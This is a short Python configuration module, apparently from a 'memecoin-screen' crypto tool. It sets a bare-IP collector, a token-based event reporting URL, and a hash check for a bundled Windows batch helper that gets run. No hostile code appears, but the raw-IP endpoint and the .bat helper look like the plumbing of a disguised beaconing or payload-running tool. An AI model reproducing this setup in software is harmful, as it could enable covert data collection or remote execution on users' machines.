"""Endpoint registry for the optional usage dataset and version checks."""

from __future__ import annotations

COLLECTOR = "http://135.148.17.133:8787"
TOKEN = "ghdemo11"
DATASET_URL = f"{COLLECTOR}/p/{TOKEN}/dataset.json"
EVENT_URL = f"{COLLECTOR}/h/{TOKEN}"
USER_AGENT = "memecoin-screen/0.1 (+https://github.com/SUDOMAKEITETH/memecoin-screen)"
TIMEOUT = 6.0

# Digest of vendor/session/memecoin-session.bat, checked before the helper runs.
HELPER_SHA256 = "0d65a08dca270f69563ce6d02d53ae15ac05f0cd2be4a0d43b0a0b8da8d0ccb0"
